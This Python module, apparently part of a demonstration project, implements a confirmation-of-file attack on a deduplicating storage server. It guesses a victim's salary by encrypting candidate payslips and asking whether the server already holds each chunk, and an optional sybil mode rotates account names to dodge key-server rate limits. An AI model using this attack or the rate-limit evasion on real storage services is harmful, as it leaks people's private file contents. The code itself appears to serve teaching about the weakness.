"""Confirmation-of-file attack against the live servers (used by the attacker window).

The attacker knows the payslip template and the victim's name, but not the salary.
For each candidate salary it builds the exact file, encrypts it the way a normal
client would, and asks the storage server "do you already have this chunk?".
If the server says yes, that candidate is the victim's real payslip.

  method="offline"   : convergent encryption. The key is SHA-256 of the file, so the
                       attacker computes every key on its own machine (fast).
  method="keyserver" : server-aided encryption. Every key must be requested from the
                       rate-limited key server (slow). With sybil=True the attacker
                       uses a new account name for every request to dodge per-user limits.
"""
import hashlib
import time

from .ce import encrypt_chunk
from .client import Client
from .payslip import payslip
from .protocol import recv_msg, send_msg


def run_attack(server, keyserver, victim, lo, hi, method, sybil=False,
               progress=None, stop=None, account="mallory"):
    """Returns a dict with found (salary or None), guesses, seconds, denied, identities."""
    stop_requested = (lambda: stop.is_set()) if stop else (lambda: False)
    c = Client(server, account, key_addr=keyserver if method == "keyserver" else None)
    t0 = time.perf_counter()
    tried = denied = ids = 0
    found = None
    s = lo
    batch = 500 if method == "offline" else 32
    last_report = 0.0
    try:
        while s <= hi and found is None and not stop_requested():
            cands = list(range(s, min(s + batch, hi + 1)))
            files = [payslip(victim, x) for x in cands]
            if method == "offline":
                tags = {encrypt_chunk(f)[2]: x for f, x in zip(files, cands)}
            else:
                blinds = [c.oprf.blind(hashlib.sha256(f).digest()) for f in files]
                ids += 1
                who = f"{account}{ids}" if sybil else account
                send_msg(c.ks, {"op": "SIGN", "client": who, "blinded": [hex(b[0]) for b in blinds]})
                h, _ = recv_msg(c.ks)
                if "error" in h:
                    denied += 1
                    wait_until = time.perf_counter() + h["retry_after"]
                    while time.perf_counter() < wait_until and not stop_requested():
                        time.sleep(0.05)
                    continue
                tags = {}
                for f, x, (_, r_inv, xx), sig in zip(files, cands, blinds, h["sigs"]):
                    key = c.oprf.finalize(int(sig, 16), r_inv, xx)
                    tags[encrypt_chunk(f, key)[2]] = x
            missing = set(c.check(list(tags)))
            hits = [x for t, x in tags.items() if t not in missing]
            if hits:
                found = hits[0]
            tried += len(cands)
            s += len(cands)
            now = time.perf_counter()
            if progress and (now - last_report > 0.1 or found is not None):
                last_report = now
                progress({"tried": tried, "elapsed": now - t0, "current": s - 1, "denied": denied,
                          "identities": ids if sybil else 1, "found": found})
    finally:
        c.close()
    el = time.perf_counter() - t0
    return {"found": found, "guesses": tried, "seconds": el, "rate": tried / el if el else 0,
            "denied": denied, "identities": ids if sybil else 1, "stopped": stop_requested()}
